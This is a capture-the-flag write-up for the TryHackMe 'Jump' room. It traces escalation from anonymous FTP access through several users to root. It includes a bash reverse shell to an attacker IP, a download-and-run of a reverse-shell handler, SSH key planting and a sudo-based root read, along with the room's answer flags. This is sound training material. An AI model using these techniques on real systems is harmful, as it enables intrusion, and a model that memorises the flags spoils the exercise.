# Jr.Pen 13.6. Jump

You’ve discovered a misconfigured internal automation pipeline running on a Linux server. The system processes recon scripts, development backups, monitoring jobs, and deployment tasks across multiple users. Each stage of the pipeline relies too heavily on the previous one. By abusing these trust boundaries, you must move laterally through the system. Your objective is to escalate from anonymous access all the way through:

`recon_user → dev_user → monitor_user → ops_user → root`

**Target Information:** 

root@ip-10-112-110-214:~# nmap -p- 10.112.184.209

Only FTP and SSH are exposed.

**Service Enumeration:** 

To gather additional information we perform service and version detection.

root@ip-10-112-110-214:~# nmap -sC -sV 10.112.184.209

<img width="700" height="167" alt="image" src="https://github.com/user-attachments/assets/12edbbed-e2fd-4e7d-a070-930f0d47dd1f" />


One finding immediately stands out: Anonymous FTP Login Allowed

incoming/   -> world writable
pub/        -> readable

**FTP Enumeration:** Connecting anonymously: ftp 10.48.139.20

Directory listing:

incoming
pub

Inside the FTP share we discovered: README.txt

<img width="373" height="85" alt="image 1" src="https://github.com/user-attachments/assets/2d62720e-e5b3-4082-872e-41cb4f6f6a0c" />

**Answer the questions below**

> What is the flag found in the recon_user’s home directory?
> 

THM{5a3f1c92-7b4e-4d91-8c2a-1f6e9b2a4c11}

```bash
wget -q [https://raw.githubusercontent.com/brightio/penelope/refs/heads/main/penelope.py](https://raw.githubusercontent.com/brightio/penelope/refs/heads/main/penelope.py) && python3 [penelope.py](http://penelope.py/)
```

With this command downloaded the standalone multi-handler reverse shell script `penelope.py` from GitHub in quiet mode and immediately executes it using Python 3. It acts as an upgraded listener/replacement for tools like `nc` (Netcat) or `rlwrap`, automatically upgrading basic Linux and Windows reverse shell connections into fully interactive, stable TTY sessions

<img width="891" height="195" alt="image 2" src="https://github.com/user-attachments/assets/92284c04-cc44-40c4-a9d6-8548e429685e" />


Using the `ls` command to find `flag.txt`.

> What is the flag found in the dev_user’s home directory?
> 

THM{8d2b7a41-3f9c-4e55-b1a2-6c7d9e8f0123}

[https://github.com/DominicBreuker/pspy/releases](https://github.com/DominicBreuker/pspy/releases) downloaded lastes pyps

<img width="543" height="115" alt="image 3" src="https://github.com/user-attachments/assets/808d9644-861c-478b-a533-fd08b7d5493f" />


Run wget http://10.113.83.114:8000/pspy64

Then gave permission chmod +x pspy64 then run ./pspy64 in recon_user account

<img width="528" height="121" alt="image 4" src="https://github.com/user-attachments/assets/366b5071-9029-4c09-b8a5-b3c8cd352d7c" />


Created ssh-keygen keys in dev_rsa.pub direction

ssh-keygen -f dev-rsa -C “Jump-dev”

<img width="921" height="79" alt="image 5" src="https://github.com/user-attachments/assets/98bee2c8-cea6-476d-bc63-73344a66f653" />


run pipelipe again

<img width="621" height="75" alt="image 6" src="https://github.com/user-attachments/assets/e123514f-0bd5-444c-bbb8-07e6afbbc7ee" />


> What is the flag found in the ops_user’s home directory?
> 

THM{c1e9a7b3-2d44-4a88-9f7e-3b6c2d5a9f77}

<img width="576" height="120" alt="image 7" src="https://github.com/user-attachments/assets/5d5de8d8-6fe9-4beb-b500-0e375821542c" />


A reverse shell script was created:

bash -i >& /dev/tcp/10.113.83.114/4444 0>&1

After waiting for the automated processing pipeline to execute the file, I received a reverse shell.

<img width="548" height="106" alt="image 8" src="https://github.com/user-attachments/assets/23e3d404-090d-48a5-972a-430bd0509888" />


run the command ssh -i dev_rsa monitor_user@$ip

<img width="680" height="136" alt="image 9" src="https://github.com/user-attachments/assets/da3e98f1-55b8-400f-9440-914c389c0bdf" />


> What is the flag found in the monitor_user’s home directory?
> 

THM{f7a2c9d1-6e33-4b55-8d11-9c0a7b2e4d88}

**Shell Stabilization:** python3 -c 'import pty; pty.spawn("/bin/bash")’

**Enumerating Trust Relationships:** find / -type f -group monitor_user 2>/dev/null

monitor_user@tryhackme-2404: ~$ nano /opt/app/deploy_helper.sh

<img width="632" height="248" alt="image 10" src="https://github.com/user-attachments/assets/fac02792-5ba9-4720-bdd7-60f9fc06489b" />


from root to connect ftp server: ssh -i dev_rsa ops_user@$ip

then run the command $ python3 -c ‘import pty; pty.spawn(”/bin/bash”)’

<img width="632" height="67" alt="image 11" src="https://github.com/user-attachments/assets/8b197de6-1847-4003-97d7-aa2a35067e14" />


> What is the flag found in the root user's home directory?
> 

THM{2b8e6c4a-1d55-4f90-a3c7-5e9d1b7f6a22}

run the command 

ops_user@tryhackme-2404: ~$ sudo -u root less /root/flag

<img width="419" height="39" alt="image 12" src="https://github.com/user-attachments/assets/1f65affe-5933-41c9-85b6-5cbe9c0c8655" />

<img width="310" height="25" alt="image 13" src="https://github.com/user-attachments/assets/16c2e8ac-2020-4d74-93f9-99a7f71b77e8" />


